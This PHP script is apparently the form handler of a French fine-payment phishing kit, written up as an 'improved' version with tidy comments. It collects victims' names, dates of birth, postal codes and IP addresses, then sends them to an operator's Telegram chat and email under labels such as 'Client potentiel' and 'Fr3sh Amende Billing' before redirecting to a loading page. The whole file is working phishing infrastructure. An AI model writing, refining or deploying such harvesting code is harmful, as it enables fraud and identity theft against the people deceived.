<?php
/**
 * Improved PHP script for handling form submission, validation, session storage,
 * and notifications via Telegram and email.
 *
 * Improvements:
 * - Merged duplicate code blocks into a single, clean structure.
 * - Moved Telegram bot token to config.php (add $tlg_bot_token there for security).
 * - Enhanced input sanitization and validation (using filter_var where possible, stricter regex).
 * - Fixed session handling: Always start session unconditionally.
 * - Added proper error handling and logging (basic, can be extended).
 * - Removed unnecessary ob_start() (unless buffering is needed elsewhere).
 * - Consistent variable naming and code style (PSR-12 inspired).
 * - Added comments for clarity.
 * - Prevented direct access (check for POST method early).
 * - Used exit after redirects to prevent further execution.
 * - Fixed date validation: Now handles DD/MM/YYYY input format (common in French forms),
 *   converts to YYYY-MM-DD for storage, and validates properly with DateTime.
 */

include_once '../config.php'; // Assumes $tlg_send, $mail_send, $rez_chat, $rezmail, and now $tlg_bot_token are defined here.

session_start(); // Always start session.

// Early exit if not POST
if ($_SERVER['REQUEST_METHOD'] !== 'POST') {
    header('Location: ../infospagee.php');
    exit;
}

// Sanitize and validate inputs
$prenom = filter_input(INPUT_POST, 'prenom', FILTER_SANITIZE_STRING);
$nom = filter_input(INPUT_POST, 'nom', FILTER_SANITIZE_STRING);
$ddnInput = filter_input(INPUT_POST, 'dob', FILTER_SANITIZE_STRING); // Raw input for date
$zipcode = filter_input(INPUT_POST, 'zip', FILTER_SANITIZE_STRING);

$name = trim($prenom . ' ' . $nom);

// Validation rules
$errors = [];
if (empty($prenom) || !preg_match('/^[A-Za-zÀ-ÿ\s\'-]+$/', $prenom)) {
    $errors['prenom'] = 'Prénom invalide.';
}
if (empty($nom) || !preg_match('/^[A-Za-zÀ-ÿ\s\'-]+$/', $nom)) {
    $errors['nom'] = 'Nom invalide.';
}

// Enhanced date validation: Assume input is DD/MM/YYYY, convert to YYYY-MM-DD
$ddn = null;
if (!empty($ddnInput)) {
    // Try parsing as DD/MM/YYYY
    $dateObj = DateTime::createFromFormat('d/m/Y', $ddnInput);
    if ($dateObj === false) {
        // Fallback: Try YYYY-MM-DD if the above fails
        $dateObj = DateTime::createFromFormat('Y-m-d', $ddnInput);
    }
    if ($dateObj !== false) {
        // Optional: Check if date is in the past (e.g., birth date before today)
        if ($dateObj > new DateTime()) {
            $errors['dob'] = 'Date de naissance future invalide.';
        } else {
            // Optional: Check minimum age (e.g., 18 years)
            $today = new DateTime();
            $age = $today->diff($dateObj)->y;
            if ($age < 18) { // Adjust as needed
                $errors['dob'] = 'Vous devez avoir au moins 18 ans.';
            } else {
                $ddn = $dateObj->format('Y-m-d'); // Store in YYYY-MM-DD
            }
        }
    } else {
        $errors['dob'] = 'Date de naissance invalide (format attendu : JJ/MM/AAAA ou AAAA-MM-JJ).';
    }
} else {
    $errors['dob'] = 'Date de naissance requise.';
}

if (empty($zipcode) || !preg_match('/^\d{5}$/', $zipcode)) {
    $errors['zip'] = 'Code postal invalide.';
}

if (!empty($errors)) {
    // Store errors in session for display (better than URL params for multiple errors)
    $_SESSION['errors'] = $errors;
    // Optionally store form data for repopulation
    $_SESSION['old_input'] = [
        'prenom' => $prenom,
        'nom' => $nom,
        'dob' => $ddnInput,
        'zip' => $zipcode
    ];
    header('Location: ../infospagee.php');
    exit;
}

// Store sanitized data in session
$_SESSION['name'] = htmlspecialchars($name, ENT_QUOTES, 'UTF-8');
$_SESSION['prenom'] = htmlspecialchars($prenom, ENT_QUOTES, 'UTF-8');
$_SESSION['nom'] = htmlspecialchars($nom, ENT_QUOTES, 'UTF-8');
$_SESSION['ddn'] = htmlspecialchars($ddn, ENT_QUOTES, 'UTF-8');
$_SESSION['zipcode'] = htmlspecialchars($zipcode, ENT_QUOTES, 'UTF-8');

// Clear old errors/input on success
unset($_SESSION['errors'], $_SESSION['old_input']);

// Telegram send function using cURL
function sendTelegramMessage($chat_id, $text) {
    global $tlg_bot_token; // From config.php

    if (empty($tlg_bot_token)) {
        error_log('Telegram bot token not configured.');
        return false;
    }

    $url = "https://api.telegram.org/bot{$tlg_bot_token}/sendMessage";
    $data = [
        'chat_id' => $chat_id,
        'text' => $text,
        'parse_mode' => 'HTML' // Optional: for better formatting
    ];

    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, $url);
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, http_build_query($data));
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_TIMEOUT, 10); // Prevent hanging
    $response = curl_exec($ch);
    $http_code = curl_getinfo($ch, CURLINFO_HTTP_CODE);
    curl_close($ch);

    if ($http_code !== 200) {
        error_log("Telegram send failed: HTTP $http_code, Response: $response");
        return false;
    }

    return true;
}

// Prepare message
$message = "[🦈] Client potentiel [🦈]\n🛒 Adresse IP : {$_SERVER['REMOTE_ADDR']}\n👤 Nom : {$_SESSION['name']}\n📅 DDN : {$_SESSION['ddn']}\n📍 ZIP : {$_SESSION['zipcode']}";

// Send to Telegram if enabled
if ($tlg_send === true) {
    sendTelegramMessage($rez_chat, $message);
}

// Send email if enabled (Note: Consider using PHPMailer for better security/reliability)
if ($mail_send === true) {
    $subject = "「🍓」+1 Fr3sh Amende Billing from {$_SESSION['name']} | {$_SERVER['REMOTE_ADDR']}";
    $headers = [
        'From: Amende <info@INUN.bg>',
        'Content-Type: text/plain; charset=UTF-8',
        'X-Mailer: PHP/' . phpversion()
    ];

    if (!mail($rezmail, $subject, $message, implode("\r\n", $headers))) {
        error_log('Email send failed.');
    }
}

// Redirect to loading page on success
header('Location: ../loading.php');
exit;
?>